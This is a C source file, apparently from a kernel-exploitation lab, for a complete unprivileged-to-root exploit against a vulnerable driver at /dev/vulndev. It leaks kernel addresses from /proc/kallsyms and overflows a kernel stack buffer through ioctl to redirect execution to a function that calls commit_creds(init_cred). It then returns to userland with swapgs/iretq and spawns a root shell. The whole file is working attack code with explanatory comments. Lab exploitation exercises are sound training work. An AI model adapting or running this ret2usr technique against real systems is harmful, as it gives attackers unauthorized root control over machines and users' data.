/* privesc_simple.c — unprivileged user -> root shell (stage: SMEP OFF)
 *
 * Exactly overflow.c, but the return address points at our escalate() instead
 * of 0xreplaced. escalate() makes us root, then returns to a shell.
 *
 * Build on host:  gcc -static -no-pie -o privesc_simple privesc_simple.c
 * Run in VM:      /mnt/shared/privesc_simple
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>

struct v_req { unsigned long len; void *buf; };
#define VULN_OVERFLOW _IOW('V', 1, struct v_req)
#define OFFSET 128

void (*commit_creds)(void *);   /* kernel function, address found at runtime */
unsigned long init_cred;        /* kernel's root ID card, address found at runtime */

unsigned long user_cs, user_ss, user_rflags, user_sp;  /* saved userland state */

/* look up a kernel symbol's address (kptr_restrict=0 in this lab lets us read it) */
unsigned long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    char line[256], sym[128];
    unsigned long addr;
    while (fgets(line, sizeof line, f))
        if (sscanf(line, "%lx %*c %127s", &addr, sym) == 2 && !strcmp(sym, name))
            return addr;
    fprintf(stderr, "symbol %s not found\n", name);
    exit(1);
}

/* remember how to get back to userland (save CS/SS/RSP/flags) */
void save_state(void)
{
    __asm__(".intel_syntax noprefix;"
            "mov user_cs, cs; mov user_ss, ss; mov user_sp, rsp;"
            "pushf; pop user_rflags;"
            ".att_syntax prefix;" ::: "memory");
}

/* we land here, back in userland, now as root */
void get_shell(void)
{
    printf("[+] uid=%d\n", getuid());   /* should be 0 */
    execl("/bin/sh", "sh", NULL);
}

/* the overwritten return address points here; runs with kernel privileges */
void escalate(void)
{
    commit_creds((void *)init_cred);    /* become root */

    /* switch back to userland and jump to get_shell() */
    __asm__(".intel_syntax noprefix;"
            "swapgs;"
            "mov r15, user_ss;     push r15;"
            "mov r15, user_sp;     push r15;"
            "mov r15, user_rflags; push r15;"
            "mov r15, user_cs;     push r15;"
            "lea r15, get_shell;   push r15;"
            "iretq;"
            ".att_syntax prefix;" ::: "memory");
}

int main(void)
{
    save_state();                                   /* step 0: remember the way home */
    user_sp = (user_sp & ~0xFUL) - 8; /* fix alignment */

    commit_creds = (void (*)(void *))ksym("commit_creds");
    init_cred    = ksym("init_cred");

    unsigned char payload[OFFSET + 8];
    memset(payload, 'A', OFFSET);                   /* fill the buffer */
    *(unsigned long *)(payload + OFFSET) = (unsigned long)&escalate;  /* aim the return */

    int fd = open("/dev/vulndev", O_RDWR);
    struct v_req req = { sizeof(payload), payload };
    ioctl(fd, VULN_OVERFLOW, &req);                 /* overflow -> ret jumps to escalate */

    printf("failed — check OFFSET\n");
    return 1;
}